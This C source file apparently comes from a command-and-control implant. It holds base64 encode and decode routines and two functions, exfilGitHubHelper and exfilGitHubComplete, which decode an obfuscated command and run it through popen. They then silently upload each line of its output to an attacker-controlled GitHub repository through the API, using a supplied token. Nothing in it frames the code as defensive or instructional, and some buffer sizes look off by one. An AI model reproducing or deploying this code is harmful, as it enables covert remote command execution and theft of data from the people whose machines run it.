int lookup(const char target){
    const char *TABLE = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    // printf("Looking up %c\n", target);
    if(target == '='){
        return 0;
    }

    char *ptr = strchr(TABLE, target);
    if(ptr != NULL){
        size_t index = ptr - TABLE;
        return index;
    }
    
    return -1; // Not found
}

char * base64decode(char * input){
    size_t length = strlen(input);
    char * decoded_text = malloc(length);
    char * encoded_text;
    
    // snprintf(decoded, sizeof(decoded), "%s", input);

    
    int current = 0;
    int position_decoded_text = 0;

    // Check whether input includes equal
    if(length%4!=0){
        if(length%4==3){
            length += 2;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "=");
        }else if(length%4==2){
            length += 3;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "==");
        }
    }else{
        length += 1;
        encoded_text = malloc(length);
        snprintf(encoded_text, length, "%s", input);
    }
    // printf("%s %c\n", encoded_text, encoded_text[current+3]);
    while((current+3)< length){
        uint32_t chunk = 
            ((uint32_t)(unsigned char) lookup(encoded_text[current])<< 18) |   
            ((uint32_t)(unsigned char) lookup(encoded_text[current+1])<< 12) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+2])<< 6) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+3]));
        // basically chunk now contains 24 bits (4*6 bits)
 
        // printf("%032b\n", chunk); 
        decoded_text[position_decoded_text++] = (char) (chunk>>16 & 0b11111111); // Shift chunk to the right and get the left most 6 bits
        decoded_text[position_decoded_text++] = (char) (chunk>>8 & 0b11111111);
        decoded_text[position_decoded_text++] = (char) (chunk & 0b11111111);

        current+=4; // go to the next 4 bytes    
    }

    decoded_text[position_decoded_text] = '\0';
    free(encoded_text);
    return decoded_text;
}


char* base64encode(const char* original_text){
    size_t length = strlen(original_text);
    char* encoded_text = malloc((length+2) /3 *4 +1); // basically round up -> divide by 3 -> multiply by 4 (Plus 1 is to account for null byte)
    if (!encoded_text) return NULL; // Malloc failed

    int current = 0;
    int position_encoded_text = 0;
    char* charset = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

    while((current+2) < length){ // basically while ceiling current index is less than the string length
        uint32_t chunk = ((uint32_t)(unsigned char)original_text[current]<< 16) | ((uint32_t)(unsigned char)original_text[current+1]<< 8) | ((uint32_t)(unsigned char)original_text[current+2]);
        // basically chunk now contains 24 bits (3*8 bits)
 
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>18 & 0b00111111)]; // Shift chunk to the right and get the left most 6 bits
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>12 & 0b00111111)];
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>6 & 0b00111111)];
        encoded_text[position_encoded_text++] = charset[(int) (chunk & 0b00111111)];

        current+=3; // go to the next 3 bytes
    }

    // if there is leftover characters
    int remainder = length - current;

    if(remainder==2){
        uint32_t chunk = ((uint32_t)(unsigned char)original_text[current]<< 16) | ((uint32_t)(unsigned char)original_text[current+1]<< 8) | 0x00; // does this work?
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>18 & 0b00111111)]; // Shift chunk to the right and get the left most 6 bits
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>12 & 0b00111111)];
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>6 & 0b00111111)];
        encoded_text[position_encoded_text++] = '=';
    }

    if(remainder==1){
        uint32_t chunk = ((uint32_t)(unsigned char)original_text[current]<< 16) | 0x0000; // does this work?
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>18 & 0b00111111)]; // Shift chunk to the right and get the left most 6 bits
        encoded_text[position_encoded_text++] = charset[(int) (chunk>>12 & 0b00111111)];
        encoded_text[position_encoded_text++] = '=';
        encoded_text[position_encoded_text++] = '=';
    }

    encoded_text[position_encoded_text] = '\0';
    return encoded_text;
}

void exfilGitHubHelper(char* github_username, char* github_repo, char* message, char* github_token){
    // Create path to file
    time_t raw_time;
    time(&raw_time);
    char path[strlen(github_username)+strlen(github_repo)+48];
    snprintf(path, sizeof(path), "repos/%s/%s/contents/%ld", github_username, github_repo, (long)raw_time);
    // printf("%s\n", path);

    // Create parameter of POST request
    char* encoded_text = base64encode(message);
    char* parameter_template = "{\"message\":\"my commit message\",\"committer\":{\"name\":\"Monalisa Octocat\",\"email\":\"octocat@github.com\"},\"content\":\"%s\"}";
    char parameter[strlen(parameter_template)+strlen(encoded_text)];
    snprintf(parameter, sizeof(parameter), parameter_template, encoded_text);
    // printf("%s\n", parameter);

    char* hostname = "api.github.com";
    char* portNumber = "443";
    PUT_HTTPS_GITHUB_SILENT(hostname, portNumber, path, parameter, github_token);

    free(encoded_text);    
}

void exfilGitHubComplete(char *command, char* github_username, char* github_repo, char *github_token){
    FILE *fp;
    char buffer[30000] = {0};  

    char *base64decoded_command = base64decode(command);
    fp = popen(base64decoded_command, "r");

    if (fp == NULL) {
        perror("popen failed");
        exit(EXIT_FAILURE);
    }
    free(base64decoded_command);

    // Case if the command output is too large
    while(fgets(buffer, sizeof(buffer), fp) != NULL) {
        // Remove newline character if present
        size_t len = strlen(buffer);
        if (len > 0 && buffer[len - 1] == '\n') {
            buffer[len - 1] = '\0';
        }
        exfilGitHubHelper(github_username, github_repo, buffer, github_token);
    }

    fclose(fp);
}